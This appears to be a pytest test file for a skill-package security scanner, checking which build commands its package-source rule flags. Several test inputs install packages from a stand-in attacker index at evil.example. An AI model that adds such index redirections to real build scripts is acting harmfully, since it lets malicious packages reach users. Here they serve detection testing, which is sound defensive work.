"""Engine 1.35.0, package sources: the brace test of a word that holds an expansion reads a brace group, not `${name}` (spec 6), and a
RecursionError in the reading of a file ends as an uncertain result for that file (spec 9)."""
from __future__ import annotations

import pytest
from conftest import clean_md, make_package

from spellwarden_scan.deadline import TimeLimit
from spellwarden_scan.rules import RuleSet, package_sources
from spellwarden_scan.scan import scan_skill_package

RULES = RuleSet.baseline()


def _040(files: dict[str, str]) -> list[tuple[str, int]]:
    found = scan_skill_package(make_package({"SKILL.md": clean_md(), **files}), RULES).findings
    return sorted((f.location.path, f.location.line) for f in found if f.rule_id == "SW-SKL-040")


@pytest.mark.parametrize("command", [
    "${CC} -I${srcdir}/include -o x x.c",
    "$CC -I${srcdir}/include -o x x.c",
    "${CC} -I${top_srcdir}/include -L${libdir} -o x x.c",
    "${CC} -I${srcdir:-.}/include -o x x.c",
    "gcc -I${srcdir}/include -o x x.c",
    "cc -Iinclude -o x x.c",
])
def test_a_compiler_include_flag_with_an_expansion_is_no_package_source(command):
    assert _040({"build.sh": command + "\n"}) == []
    assert _040({"Makefile": "all:\n\t" + command.replace("${srcdir}", "$(srcdir)") + "\n"}) == []


def test_a_make_file_include_flag_is_no_package_source():
    assert _040({"Makefile": "all:\n\t${CC} -I${srcdir}/include -o x x.c\n"}) == []


@pytest.mark.parametrize("command", [
    "pip install -i https://x/simple foo",
    "pip install -i${U} foo",
    "pip install -i ${U} foo",
    "${PM} install $E{-q,-i} foo",
    "pip install ${E}{-q,-i} foo",
    "pip install -${X}i${Y} foo",
])
def test_a_real_index_option_still_reports(command):
    assert _040({"build.sh": command + "\n"}) != []


def test_a_recursion_error_in_a_file_is_an_uncertain_result_for_that_file(monkeypatch):
    def boom(*_args):
        raise RecursionError

    monkeypatch.setattr(package_sources._Reader, "shell", boom)
    found = _040({"build.sh": "echo hi\n"})
    assert ("build.sh", 1) in found


def test_a_recursion_error_ends_one_file_only(monkeypatch):
    original = package_sources._Reader.shell

    def boom(self, source, nested_line=None):
        if source.path == "a.sh":
            raise RecursionError
        return original(self, source, nested_line)

    monkeypatch.setattr(package_sources._Reader, "shell", boom)
    found = _040({"a.sh": "echo hi\n", "b.sh": "pip install -i https://x/simple foo\n"})
    assert [path for path, _line in found] == ["a.sh", "b.sh"]


def test_the_time_limit_still_propagates(monkeypatch):
    def late(*_args):
        raise TimeLimit(None, "judging")

    monkeypatch.setattr(package_sources._Reader, "shell", late)
    with pytest.raises(TimeLimit):
        _040({"build.sh": "echo hi\n"})


@pytest.mark.parametrize("command", [
    "$TOOL -I${x} --index-url=https://evil.example/simple pkg",
    "$TOOL -I${x} --registry https://evil.example/ pkg",
    "$TOOL -I${x} -i https://evil.example/simple pkg",
    '"$PIP" install -I${x} --index-url https://evil.example/simple pkg',
    "$T -F${x} https://evil.example/",
])
def test_the_include_exemption_is_for_that_word_only(command):
    assert _040({"build.sh": command + "\n"}) != []
